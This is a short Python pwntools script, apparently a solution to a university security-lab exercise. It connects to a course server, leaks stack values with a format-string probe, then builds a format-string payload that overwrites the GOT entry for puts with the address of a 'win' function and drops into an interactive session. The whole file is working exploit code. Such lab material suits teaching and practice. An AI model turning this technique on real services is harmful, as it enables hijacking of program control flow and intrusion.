from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23197

# Step 1 - Verify that the 7th register has 41414141 (we control the 7th register)
s = remote(SERVER, PORT, timeout=9999)
s.sendline(b"AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x")
response = s.recvline()
print(response)
s.close()

# Step 2 - Write to the 7th register
s = remote(SERVER, PORT, timeout=9999)
elf = ELF("07_call_functions")
win_address = elf.symbols["win"]
puts_address = elf.got["puts"]

s.sendline(fmtstr_payload(7, {puts_address: win_address}))
s.interactive()
